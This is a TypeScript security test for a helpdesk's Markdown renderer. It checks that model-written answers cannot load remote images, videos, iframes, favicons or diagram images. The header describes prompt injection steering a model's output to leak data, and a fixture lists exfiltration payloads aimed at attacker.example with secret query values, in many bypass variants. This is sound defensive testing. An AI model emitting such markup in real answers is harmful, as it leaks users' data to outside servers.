// Text a model wrote loads nothing from another site by itself (security
// review, input F4).
//
// An Ask answer and Claude's text in the desk were rendered as full
// Markdown. What a model writes can be steered by the documents and tickets
// it read (prompt injection), and an image, a video, an embed, a site-icon
// chip or a Mermaid image shape loads the moment the answer renders, with
// an address the injected text chose: a way to send what the model saw to
// someone else's server without a click. MarkdownView's `modelOutput` keeps
// only what stays on this workspace's origin; links stay, as plain links.
//
// Rendered to static markup, as test/markdown-inline.test.ts does.
//
// Run: npx tsx --tsconfig ./tsconfig.test.json --test test/sec-model-output.test.ts

import { test, describe } from "node:test";
import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import { join } from "node:path";
import { createElement } from "react";
import { renderToStaticMarkup } from "react-dom/server";
import { MarkdownView } from "../src/components/MarkdownView";
import { isSameOriginAddress, modelOutputUrl } from "../src/lib/md-url-rewrite";

const render = (content: string, modelOutput: boolean) => renderToStaticMarkup(createElement(MarkdownView, { content, modelOutput }));

const EVIL = "attacker.example";

/** Every way an answer could make the page load an address by itself. */
const HOSTILE = [
  `![chart](https://${EVIL}/p.png?d=SECRET1)`,
  `![chart](//${EVIL}/p.png?d=SECRET2)`,
  `![chart](<https://${EVIL}/p.png?d=SECRET3> "w=50%")`,
  `<img src="https://${EVIL}/raw.png?d=SECRET4" alt="raw">`,
  `<img src="/\\${EVIL}/slash.png?d=SECRET5">`,
  `<img src="\\\\${EVIL}/unc.png?d=SECRET6">`,
  `<img src=" https://${EVIL}/space.png?d=SECRET7">`,
  `<img src="/api/attachments/1" srcset="https://${EVIL}/set.png?d=SECRET8 2x">`,
  `<img src="data:image/gif;base64,R0lGODlhAQABAAAAACw=">`,
  `![ref][r]`,
  ``,
  `[r]: https://${EVIL}/ref.png?d=SECRET9`,
  ``,
  `::video[Demo]{src="https://${EVIL}/v.mp4?d=SECRET10" poster="https://${EVIL}/poster.png?d=SECRET11"}`,
  ``,
  `::embed{src="https://${EVIL}/frame?d=SECRET12" height="300"}`,
  ``,
  `<video src="https://${EVIL}/tag.mp4?d=SECRET13"></video>`,
  ``,
  `<iframe src="https://${EVIL}/iframe?d=SECRET14"></iframe>`,
].join("\n");

describe("the address rule for model output", () => {
  test("same origin means a relative address the browser keeps on this host", () => {
    for (const ok of ["/api/attachments/5", "/api/attachments/5?x=1#y", "/doc/3", "file.png", "./a/b.png", "../up.png", "?q=1"]) {
      assert.equal(isSameOriginAddress(ok), true, ok);
    }
    for (const no of [
      `https://${EVIL}/x.png`,
      `http://${EVIL}/x.png`,
      `//${EVIL}/x.png`,
      `/\\${EVIL}/x.png`,
      `\\\\${EVIL}\\x.png`,
      `\\/${EVIL}/x.png`,
      ` //${EVIL}/x.png`,
      `\t//${EVIL}/x.png`,
      `/\t/${EVIL}/x.png`,
      `https:${EVIL}/x.png`,
      `HTTPS://${EVIL}/x.png`,
      "http://same-origin.invalid/x.png",
      "data:image/png;base64,AAAA",
      "blob:https://x/1",
      "javascript:alert(1)",
      "",
      "   ",
    ]) {
      assert.equal(isSameOriginAddress(no), false, JSON.stringify(no));
    }
  });

  test("what loads by itself is dropped unless same-origin; a link's address stays", () => {
    const img = { tagName: "img", attribute: "src" };
    assert.equal(modelOutputUrl(`https://${EVIL}/x.png`, img), null);
    assert.equal(modelOutputUrl("/api/attachments/5", img), "/api/attachments/5");
    for (const attribute of ["src", "poster", "dataSrc", "data-src", "dataPoster", "data-poster"]) {
      assert.equal(modelOutputUrl(`https://${EVIL}/x`, { tagName: "div", attribute }), null, attribute);
    }
    assert.equal(modelOutputUrl(`https://${EVIL}/page`, { tagName: "a", attribute: "href" }), `https://${EVIL}/page`);
  });
});

describe("an answer rendered as model output", () => {
  test("no image, video or embed from another site survives", () => {
    const html = render(HOSTILE, true);
    assert.ok(!html.includes(EVIL), `nothing points at the other site:\n${html}`);
    assert.ok(!/SECRET\d+/.test(html));
    assert.ok(!html.includes("data:image"), "nor a data: image");
    assert.ok(!html.includes("<iframe") && !html.includes("<video") && !html.includes("srcset") && !html.includes("srcSet"));
    // The same-origin image of the srcset case stays, without its srcset.
    assert.match(html, /src="\/api\/attachments\/1"/);
  });

  test("an image of this workspace still shows", () => {
    const html = render("Here it is:\n\n![diagram](/api/attachments/42)\n", true);
    assert.match(html, /<img[^>]+src="\/api\/attachments\/42"/);
  });

  test("a link stays a link, without the site-icon chip that would fetch the site", () => {
    const html = render(`See [the vendor page](https://${EVIL}/docs?d=x) and [our runbook](/doc/7) and <https://${EVIL}/auto>.`, true);
    assert.match(html, new RegExp(`<a href="https://${EVIL}/docs\\?d=x" target="_blank" rel="noopener noreferrer">the vendor page</a>`));
    assert.match(html, /<a href="\/doc\/7">our runbook<\/a>/);
    assert.ok(!html.includes("/api/favicon"), "no favicon request is made for a host the answer names");
    assert.ok(!html.includes("ext-link"));
    assert.ok(!html.includes("<img"));
  });

  test("diagram fences show as code: nothing is rendered or sent", () => {
    const mermaid = "```mermaid\nflowchart LR\n  A@{ img: \"https://" + EVIL + "/m.png?d=SECRET\", label: \"x\" }\n```\n";
    const puml = "```plantuml\nAlice -> Bob : <img:https://" + EVIL + "/p.png>\n```\n";
    for (const fence of [mermaid, puml]) {
      const html = render(fence, true);
      assert.ok(!html.includes("Rendering diagram"), "no diagram renderer is mounted");
      assert.match(html, /<code/);
      assert.ok(!/<img|<image|<svg[^>]*role="img"/.test(html));
    }
    // A document still renders its diagrams.
    assert.ok(render(mermaid, false).includes("Rendering diagram"));
    assert.ok(render(puml, false).includes("Rendering diagram"));
  });

  test("a document (not model output) is rendered as before", () => {
    const html = render(`![chart](https://${EVIL}/p.png)\n\n[site](https://${EVIL}/)\n`, false);
    assert.ok(html.includes(`https://${EVIL}/p.png`), "a document's author may place a remote image");
    assert.ok(html.includes("/api/favicon?host="), "and its outside links are chips");
  });
});

describe("where model output is rendered", () => {
  test("the Ask answer, Claude's text in the desk and Claude's draft all pass modelOutput", () => {
    const src = (p: string) => readFileSync(join(__dirname, "..", "src", "components", p), "utf8");
    const uses = (text: string) => [...text.matchAll(/<MarkdownView\b[^>]*>/g)].map((m) => m[0]);
    // 1.29.6: one place draws an answer, a follow-up's and a paused plan's included; the page itself draws none.
    const ask = uses(src("search/AnswerCard.tsx"));
    assert.equal(ask.length, 1);
    assert.match(ask[0], /answer\.answer/);
    assert.match(ask[0], /\bmodelOutput\b/);
    for (const file of ["SearchClient.tsx", "search/Results.tsx", "search/Failed.tsx", "search/FilterMenus.tsx"]) assert.deepEqual(uses(src(file)), [], file);
    for (const file of ["helpdesk/desk/claude/ClaudePanel.tsx", "helpdesk/desk/ticket/ClaudeDraftCard.tsx"]) {
      const all = uses(src(file));
      assert.ok(all.length >= 1, file);
      for (const u of all) assert.match(u, /\bmodelOutput\b/, `${file}: ${u}`);
    }
  });
});
